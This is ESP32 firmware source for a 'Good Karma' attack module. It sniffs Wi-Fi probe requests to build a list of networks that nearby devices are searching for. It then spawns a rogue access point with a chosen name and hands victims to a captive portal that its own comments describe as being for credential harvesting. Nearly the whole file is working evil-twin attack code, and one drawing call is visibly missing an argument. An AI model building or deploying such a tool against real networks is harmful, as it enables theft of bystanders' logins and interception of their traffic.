// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// Figlicious2 Good Karma Module (Pure ESP-IDF)
// Probe request listener + rogue AP responder
// FIGlicious Good Karma implementation
// Created: 2026-02-16
//
// Phase 1: COLLECT — sniff probe requests, build SSID pool
// Phase 2: ATTACK — spawn matching rogue AP, harvest credentials
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

#include "good_karma.h"
#include "captive_portal.h"
#include "touch_buttons.h"
#include "shared.h"
#include "utils.h"
#include "icon.h"
#include "henny_penny_font.h"

#include <cstdio>
#include <cstdarg>
#include <cstring>
#include <strings.h>

#include "bsp/display.hpp"
#include "bsp/touch.hpp"

#include "driver/gpio.h"
#include "esp_err.h"
#include "esp_log.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

namespace figlicious::bsp {}
namespace GoodKarma {

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// DRIVER REFERENCES (owned by main.cpp)
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static bsp::Display* gDisplay = nullptr;
static bsp::Touch*   gTouch   = nullptr;

void GoodKarma::setDisplay(bsp::Display& display) { gDisplay = &display; }
void GoodKarma::setTouch(bsp::Touch& touch)   { gTouch   = &touch; }

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// LOGGING
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static constexpr const char* kTag = "GK";

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// CONFIGURATION
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

#define GK_MAX_SSIDS        32      // Max unique SSIDs to track
#define GK_MAX_SSID_LEN     33      // Max SSID length + null
#define GK_MAX_DISPLAY      10      // Max SSIDs shown on screen
#define GK_DISPLAY_MS       300     // Display update interval
#define GK_BLINK_MS         400     // Blink interval
#define GK_CHANNEL_HOP_MS   500     // Channel hop interval

// Channel hop sequence — priority channels first
static const uint8_t hopChannels[] = { 1, 6, 11, 2, 3, 4, 5, 7, 8, 9, 10, 12, 13 };
static const int hopChannelCount = 13;

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// STATE
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

enum Phase { PHASE_COLLECT, PHASE_ATTACK };
static Phase currentPhase = PHASE_COLLECT;
static bool exitRequested = false;

// Collected SSIDs
struct ProbeEntry {
    char ssid[GK_MAX_SSID_LEN];
    uint8_t clientMAC[6];       // Last client that probed for this
    int probeCount;             // How many times probed
    uint32_t lastSeen;          // millis() of last probe
};
static ProbeEntry ssidPool[GK_MAX_SSIDS];
static int ssidCount = 0;
static int selectedSSID = -1;

// Stats
static volatile uint32_t totalProbes = 0;
static volatile uint32_t uniqueClients = 0;

// Client MAC tracking for unique count
#define GK_MAX_CLIENTS 64
static uint8_t seenClients[GK_MAX_CLIENTS][6];
static int clientCount = 0;

// Timing
static uint32_t lastDisplay = 0;
static uint32_t lastBlink = 0;
static uint32_t lastChannelHop = 0;
static bool blinkState = false;
static int currentHopIndex = 0;
static int scrollOffset = 0;

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// HELPERS
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static uint32_t millisNow() {
    return static_cast<uint32_t>(esp_timer_get_time() / 1000ULL);
}

static void delayMs(uint32_t ms) {
    vTaskDelay(pdMS_TO_TICKS(ms));
}

static bool drawReady() {
    return gDisplay != nullptr && gDisplay->ready();
}

static void fillScreen(uint16_t color) {
    if (drawReady()) gDisplay->fillScreen(color);
}

static void fillRect(int x, int y, int w, int h, uint16_t color) {
    if (drawReady()) gDisplay->fillRect(x, y, w, h, color);
}

static void drawRect(int x, int y, int w, int h, uint16_t color) {
    if (drawReady()) gDisplay->drawRect(x, y, w, h, color);
}

static void drawRoundRect(int x, int y, int w, int h, int r, uint16_t color) {
    if (drawReady()) gDisplay->drawRect(x, y, w, h, color);
}

static void fillRoundRect(int x, int y, int w, int h, int r, uint16_t color) {
    if (drawReady()) gDisplay->fillRect(x, y, w, h, color);
}

static void drawLine(int x0, int y0, int x1, int y1, uint16_t color) {
    // bsp::Display has no drawLine; emulate horizontal lines with fillRect.
    if (!drawReady()) return;
    if (y0 == y1) {
        gDisplay->fillRect(x0, y0, x1 - x0 + 1, 1, color);
    }
}

static void drawMonoIcon(int x, int y, const unsigned char* bits, uint16_t color) {
    if (!drawReady()) return;
    // icon.h bitmaps are 16x16px stored as 32 bytes (2 bytes/row packed MSB-first).
    // Each row: 2 bytes, bit 15 = leftmost pixel.
    std::uint16_t pixels[16 * 16];
    for (int row = 0; row < 16; ++row) {
        uint16_t bitsRow = (static_cast<uint16_t>(bits[row * 2]) << 8) | bits[row * 2 + 1];
        for (int col = 0; col < 16; ++col) {
            bool on = (bitsRow >> (15 - col)) & 0x1;
            pixels[row * 16 + col] = on ? color : FIGLICIOUS_BLACK;
        }
    }
    gDisplay->drawBitmap(x, y, 16, 16, pixels, 1);
}

static void drawText(int x, int y, const char* text, uint16_t fg, uint16_t bg, uint8_t scale = 1) {
    if (drawReady()) gDisplay->drawText(x, y, text, fg, bg, scale);
}

// Touch helpers
static bool getTouchPoint(uint16_t* tx, uint16_t* ty) {
    return ::getTouchPoint(tx, ty);
}

static void waitForTouchRelease() {
    ::waitForTouchRelease();
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// ICON BAR
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void drawGKIconBar() {
    drawLine(0, ICON_BAR_TOP, SCREEN_WIDTH, ICON_BAR_TOP, FIGLICIOUS_MAGENTA);
    fillRect(0, ICON_BAR_Y, SCREEN_WIDTH, ICON_BAR_H, FIGLICIOUS_DARK);
    drawMonoIcon(10, ICON_BAR_Y, bitmap_icon_go_back, FIGLICIOUS_MAGENTA);
    drawLine(0, ICON_BAR_BOTTOM, SCREEN_WIDTH, ICON_BAR_BOTTOM, FIGLICIOUS_HOTPINK);
}

static bool isGKBackTapped() {
    uint16_t tx, ty;
    if (getTouchPoint(&tx, &ty)) {
        if (ty >= (ICON_BAR_Y - 2) && ty <= (ICON_BAR_BOTTOM + 4) && tx >= 10 && tx < 30) {
            delayMs(150);
            return true;
        }
    }
    return false;
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// CLIENT TRACKING
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static bool isClientSeen(const uint8_t* mac) {
    for (int i = 0; i < clientCount; i++) {
        if (memcmp(seenClients[i], mac, 6) == 0) return true;
    }
    return false;
}

static void addClient(const uint8_t* mac) {
    if (clientCount < GK_MAX_CLIENTS && !isClientSeen(mac)) {
        memcpy(seenClients[clientCount], mac, 6);
        clientCount++;
        uniqueClients = clientCount;
    }
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// SSID POOL MANAGEMENT
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static int findSSID(const char* ssid) {
    for (int i = 0; i < ssidCount; i++) {
        if (strcasecmp(ssidPool[i].ssid, ssid) == 0) return i;
    }
    return -1;
}

static void addSSID(const char* ssid, const uint8_t* clientMAC) {
    if (strlen(ssid) == 0) return;  // Ignore broadcast probes

    int idx = findSSID(ssid);
    if (idx >= 0) {
        ssidPool[idx].probeCount++;
        ssidPool[idx].lastSeen = millisNow();
        memcpy(ssidPool[idx].clientMAC, clientMAC, 6);
    } else if (ssidCount < GK_MAX_SSIDS) {
        strncpy(ssidPool[ssidCount].ssid, ssid, GK_MAX_SSID_LEN - 1);
        ssidPool[ssidCount].ssid[GK_MAX_SSID_LEN - 1] = '\0';
        memcpy(ssidPool[ssidCount].clientMAC, clientMAC, 6);
        ssidPool[ssidCount].probeCount = 1;
        ssidPool[ssidCount].lastSeen = millisNow();
        ssidCount++;
    }
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// PROMISCUOUS CALLBACK — PROBE REQUEST SNIFFER
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void IRAM_ATTR goodKarmaCallback(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (type != WIFI_PKT_MGMT) return;

    wifi_promiscuous_pkt_t* pkt = reinterpret_cast<wifi_promiscuous_pkt_t*>(buf);
    const uint8_t* payload = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 24) return;

    // Check for Probe Request: Type=0 (Mgmt), Subtype=4
    uint16_t frameCtrl = (uint16_t)payload[0] | ((uint16_t)payload[1] << 8);
    uint8_t frameType = (frameCtrl & 0x0C) >> 2;
    uint8_t frameSubType = (frameCtrl & 0xF0) >> 4;

    if (frameType != 0x00 || frameSubType != 0x04) return;

    totalProbes++;

    // Source MAC is at offset 10 (Address 2 = SA)
    const uint8_t* srcMAC = payload + 10;
    addClient(srcMAC);

    // Extract SSID from tagged parameters
    int pos = 24;
    while (pos + 2 <= len) {
        uint8_t tagNum = payload[pos];
        uint8_t tagLen = payload[pos + 1];

        if (pos + 2 + tagLen > len) break;

        if (tagNum == 0 && tagLen > 0 && tagLen < GK_MAX_SSID_LEN) {
            char ssid[GK_MAX_SSID_LEN];
            memcpy(ssid, payload + pos + 2, tagLen);
            ssid[tagLen] = '\0';

            bool valid = true;
            for (int i = 0; i < tagLen; i++) {
                if (ssid[i] < 0x20 || ssid[i] > 0x7E) {
                    valid = false;
                    break;
                }
            }
            if (valid) {
                addSSID(ssid, srcMAC);
            }
            break;
        }

        pos += 2 + tagLen;
    }
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// WIFI INIT FOR COLLECTION
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void startCollection() {
    ESP_LOGI(kTag, "===== startCollection BEGIN =====");

    wifi_mode_t mBefore;
    esp_wifi_get_mode(&mBefore);
    ESP_LOGI(kTag, "WiFi mode before init: %d", (int)mBefore);

    // Full WiFi reset
    esp_wifi_set_mode(WIFI_MODE_NULL);
    delayMs(100);

    esp_wifi_set_mode(WIFI_MODE_STA);
    delayMs(100);

    esp_wifi_disconnect();
    delayMs(100);

    wifi_mode_t mAfter;
    esp_wifi_get_mode(&mAfter);
    ESP_LOGI(kTag, "WiFi mode after STA init: %d", (int)mAfter);

    // Promiscuous mode — management frames only (probes)
    wifi_promiscuous_filter_t filt;
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
    esp_err_t e1 = esp_wifi_set_promiscuous_filter(&filt);
    ESP_LOGI(kTag, "set_promiscuous_filter: %s (0x%x)", esp_err_to_name(e1), e1);

    esp_err_t e2 = esp_wifi_set_promiscuous_rx_cb(goodKarmaCallback);
    ESP_LOGI(kTag, "set_promiscuous_rx_cb: %s (0x%x)", esp_err_to_name(e2), e2);

    esp_err_t e3 = esp_wifi_set_promiscuous(true);
    ESP_LOGI(kTag, "set_promiscuous(true): %s (0x%x)", esp_err_to_name(e3), e3);

    esp_err_t e4 = esp_wifi_set_channel(hopChannels[0], WIFI_SECOND_CHAN_NONE);
    ESP_LOGI(kTag, "set_channel(%d): %s (0x%x)", hopChannels[0], esp_err_to_name(e4), e4);

    ESP_LOGI(kTag, "===== startCollection END =====");
}

static void stopCollection() {
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    esp_wifi_disconnect();
    esp_wifi_set_mode(WIFI_MODE_NULL);
    ESP_LOGI(kTag, "Collection stopped");
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// UI: COLLECTION SCREEN
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void drawCollectScreen() {
    fillScreen(FIGLICIOUS_BLACK);
    drawStatusBar(*gDisplay);
    drawGKIconBar();
    // Glitch text replaced with Henny Penny font
    {
        int y = 55;
        gDisplay->drawText(11, y + 1, "GOOD KARMA", FIGLICIOUS_BLACK, FIGLICIOUS_BLACK, 2);
        gDisplay->drawText(10, y, "GOOD KARMA", FIGLICIOUS_MAGENTA, FIGLICIOUS_BLACK, 2);
    }
    drawLine(0, 58, SCREEN_WIDTH, 58, FIGLICIOUS_HOTPINK);

    // Stats labels
    drawText(10, 64, "PROBES:", FIGLICIOUS_HOTPINK, FIGLICIOUS_BLACK, 1);
    drawText(100, 64, "SSIDs:", FIGLICIOUS_HOTPINK, FIGLICIOUS_BLACK, 1);
    drawText(175, 64, "CLIENTS:", FIGLICIOUS_HOTPINK, FIGLICIOUS_BLACK, 1);

    drawLine(5, 76, GRAPH_PADDED_W, 76, FIGLICIOUS_VIOLET);

    // Column headers
    drawText(10, 80, "SSID", FIGLICIOUS_HOTPINK, FIGLICIOUS_BLACK, 1);
    drawText(175, 80, "CNT", FIGLICIOUS_HOTPINK, FIGLICIOUS_BLACK, 1);
    drawText(205, 80, "CLIENT", FIGLICIOUS_HOTPINK, FIGLICIOUS_BLACK, 1);
    drawLine(5, 90, GRAPH_PADDED_W, 90, FIGLICIOUS_GUNMETAL);

    // Footer
    drawText(10, SCREEN_HEIGHT - 20, "Tap SSID to spawn rogue AP", FIGLICIOUS_GUNMETAL, FIGLICIOUS_BLACK, 1);
}

static void updateCollectDisplay() {
    // Stats values
    char buf[16];
    fillRect(50, 64, 45, 10, FIGLICIOUS_BLACK);
    snprintf(buf, sizeof(buf), "%u", totalProbes);
    drawText(50, 64, buf, FIGLICIOUS_MAGENTA, FIGLICIOUS_BLACK, 1);

    fillRect(140, 64, 30, 10, FIGLICIOUS_BLACK);
    snprintf(buf, sizeof(buf), "%d", ssidCount);
    drawText(140, 64, buf, FIGLICIOUS_MAGENTA, FIGLICIOUS_BLACK, 1);

    fillRect(SCREEN_WIDTH - 15, 64, 15, 10, FIGLICIOUS_BLACK);
    snprintf(buf, sizeof(buf), "%u", uniqueClients);
    drawText(SCREEN_WIDTH - 15, 64, buf, FIGLICIOUS_MAGENTA, FIGLICIOUS_BLACK, 1);

    // Channel indicator
    fillRect(200, SCREEN_HEIGHT - 20, 40, 10, FIGLICIOUS_BLACK);
    uint16_t chColor = blinkState ? FIGLICIOUS_MAGENTA : FIGLICIOUS_GUNMETAL;
    snprintf(buf, sizeof(buf), "CH:%d", hopChannels[currentHopIndex]);
    drawText(200, SCREEN_HEIGHT - 20, buf, chColor, FIGLICIOUS_BLACK, 1);

    // SSID list
    int listY = 92;
    int lineH = 19;
    int listH = SCREEN_HEIGHT - 30 - listY;
    fillRect(5, listY, GRAPH_PADDED_W, listH, FIGLICIOUS_BLACK);

    int showCount = ssidCount - scrollOffset;
    if (showCount > GK_MAX_DISPLAY) showCount = GK_MAX_DISPLAY;

    int ssidMaxChars = (SCREEN_WIDTH > 240) ? 26 : 21;

    for (int i = 0; i < showCount; i++) {
        int idx = i + scrollOffset;
        int y = listY + 2 + (i * lineH);

        ProbeEntry& entry = ssidPool[idx];

        bool recent = (millisNow() - entry.lastSeen) < 3000;

        uint16_t ssidColor = recent ? FIGLICIOUS_MAGENTA : FIGLICIOUS_VIOLET;
        char truncSSID[28];
        strncpy(truncSSID, entry.ssid, ssidMaxChars);
        truncSSID[ssidMaxChars] = '\0';
        drawText(10, y, truncSSID, ssidColor, FIGLICIOUS_BLACK, 1);

        drawText(175, y, "", FIGLICIOUS_GUNMETAL, FIGLICIOUS_BLACK, 1);
        snprintf(buf, sizeof(buf), "%d", entry.probeCount);
        drawText(175, y, buf, FIGLICIOUS_GUNMETAL, FIGLICIOUS_BLACK, 1);

        drawText(200, y, "", FIGLICIOUS_GUNMETAL, FIGLICIOUS_BLACK, 1);
        snprintf(buf, sizeof(buf), "%02X%02X%02X",
                 entry.clientMAC[3], entry.clientMAC[4], entry.clientMAC[5]);
        drawText(200, y, buf, FIGLICIOUS_GUNMETAL, FIGLICIOUS_BLACK, 1);

        drawLine(10, y + lineH - 3, CONTENT_INNER_W, FIGLICIOUS_DARK);
    }

    if (ssidCount == 0) {
        drawText(30, 150, "", FIGLICIOUS_GUNMETAL, FIGLICIOUS_BLACK, 1);
        if (blinkState) {
            drawText(30, 150, "Listening for probes...", FIGLICIOUS_GUNMETAL, FIGLICIOUS_BLACK, 1);
        } else {
            drawText(30, 150, "Channel hopping...", FIGLICIOUS_GUNMETAL, FIGLICIOUS_BLACK, 1);
        }
    }
}

static int checkSSIDListTouch() {
    uint16_t tx, ty;
    if (!getTouchPoint(&tx, &ty)) return -1;
    int listY = 92;
    int lineH = 19;
    int listBottom = listY + GK_MAX_DISPLAY * lineH;
    if (ty < listY || ty > listBottom) return -1;

    int index = (ty - listY) / lineH + scrollOffset;
    if (index < 0 || index >= ssidCount) return -1;

    delayMs(200);
    return index;
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// UI: ATTACK SCREEN
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

static void drawAttackScreen() {
    fillScreen(FIGLICIOUS_BLACK);
    drawStatusBar(*gDisplay);
    drawGKIconBar();
    {
        int y = 55;
        gDisplay->drawText(11, y + 1, "GOOD KARMA", FIGLICIOUS_BLACK, FIGLICIOUS_BLACK, 2);
        gDisplay->drawText(10, y, "GOOD KARMA", FIGLICIOUS_MAGENTA, FIGLICIOUS_BLACK, 2);
    }
    drawLine(0, 58, SCREEN_WIDTH, 58, FIGLICIOUS_HOTPINK);

    // Target SSID
    drawText(10, 68, "TARGET:", FIGLICIOUS_HOTPINK, FIGLICIOUS_BLACK, 1);
    drawText(60, 68, ssidPool[selectedSSID].ssid, FIGLICIOUS_MAGENTA, FIGLICIOUS_BLACK, 1);

    drawLine(5, 82, GRAPH_PADDED_W, 82, FIGLICIOUS_VIOLET);

    // Status
    drawText(10, 90, "Spawning rogue AP...", FIGLICIOUS_HOTPINK, FIGLICIOUS_BLACK, 1);

    drawText(10, 110, "AP SSID: ", FIGLICIOUS_MAGENTA, FIGLICIOUS_BLACK, 1);
    drawText(60, 110, ssidPool[selectedSSID].ssid, FIGLICIOUS_MAGENTA, FIGLICIOUS_BLACK, 1);

    drawText(10, 130, "Handing off to Captive Portal", FIGLICIOUS_MAGENTA, FIGLICIOUS_BLACK, 1);
    drawText(10, 148, "GARMR engine for credential", FIGLICIOUS_MAGENTA, FIGLICIOUS_BLACK, 1);
    drawText(10, 166, "harvest...", FIGLICIOUS_MAGENTA, FIGLICIOUS_BLACK, 1);
}

// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
// PUBLIC API
// ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

void GoodKarma::setup() {
    currentPhase = PHASE_COLLECT;
    exitRequested = false;
    selectedSSID = -1;
    ssidCount = 0;
    totalProbes = 0;
    uniqueClients = 0;
    clientCount = 0;
    scrollOffset = 0;
    currentHopIndex = 0;
    lastDisplay = lastBlink = lastChannelHop = 0;
    blinkState = false;

    memset(ssidPool, 0, sizeof(ssidPool));
    memset(seenClients, 0, sizeof(seenClients));

    drawCollectScreen();
    startCollection();
}

void GoodKarma::loop() {
    if (exitRequested) return;

    touchButtonsUpdate();

    // Back button
    if (isGKBackTapped() || buttonPressed(BTN_BACK)) {
        if (currentPhase == PHASE_ATTACK) {
            CaptivePortal::stopPortal();
            CaptivePortal::cleanup();
            currentPhase = PHASE_COLLECT;
            drawCollectScreen();
            startCollection();
            return;
        }
        exitRequested = true;
        return;
    }

    // BOOT button as back
    // (BOOT button handling is done via GPIO in main.cpp or touch driver)

    if (currentPhase == PHASE_COLLECT) {
        // Channel hopping
        if (millisNow() - lastChannelHop >= GK_CHANNEL_HOP_MS) {
            currentHopIndex = (currentHopIndex + 1) % hopChannelCount;
            esp_wifi_set_channel(hopChannels[currentHopIndex], WIFI_SECOND_CHAN_NONE);
            lastChannelHop = millisNow();
        }

        // Check for SSID selection
        int tapped = checkSSIDListTouch();
        if (tapped >= 0) {
            selectedSSID = tapped;

            stopCollection();

            drawAttackScreen();
            delayMs(1000);

            CaptivePortal::setSSID(ssidPool[selectedSSID].ssid);
            CaptivePortal::setup();
            CaptivePortal::startPortal();

            currentPhase = PHASE_ATTACK;
            return;
        }

        // Scroll support — check touches at top/bottom edges
        uint16_t tx, ty;
        if (getTouchPoint(&tx, &ty)) {
            int listBottom = 92 + GK_MAX_DISPLAY * 19;
            if (ty > listBottom && ty < (listBottom + 16) && ssidCount > GK_MAX_DISPLAY) {
                if (scrollOffset < ssidCount - GK_MAX_DISPLAY) {
                    scrollOffset++;
                    delayMs(150);
                }
            } else if (ty > 58 && ty < 76 && scrollOffset > 0) {
                scrollOffset--;
                delayMs(150);
            }
        }

        // Blink
        if (millisNow() - lastBlink >= GK_BLINK_MS) {
            blinkState = !blinkState;
            lastBlink = millisNow();
            ESP_LOGI(kTag, "callbacks=0 probes=%u ssids=%d clients=%d ch=%d",
                     totalProbes, ssidCount, clientCount, hopChannels[currentHopIndex]);
        }

        // Update display
        if (millisNow() - lastDisplay >= GK_DISPLAY_MS) {
            updateCollectDisplay();
            lastDisplay = millisNow();
        }
    } else {
        // ATTACK PHASE — run captive portal loop
        CaptivePortal::loop();

        // Check if portal exited
        if (CaptivePortal::isExitRequested()) {
            CaptivePortal::stopPortal();
            CaptivePortal::cleanup();
            currentPhase = PHASE_COLLECT;
            drawCollectScreen();
            startCollection();
        }
    }

    delayMs(10);
}

bool GoodKarma::isExitRequested() {
    return exitRequested;
}

void GoodKarma::cleanup() {
    if (currentPhase == PHASE_COLLECT) {
        stopCollection();
    } else {
        CaptivePortal::stopPortal();
        CaptivePortal::cleanup();
    }
    exitRequested = false;
    currentPhase = PHASE_COLLECT;
}

}  // namespace GoodKarma
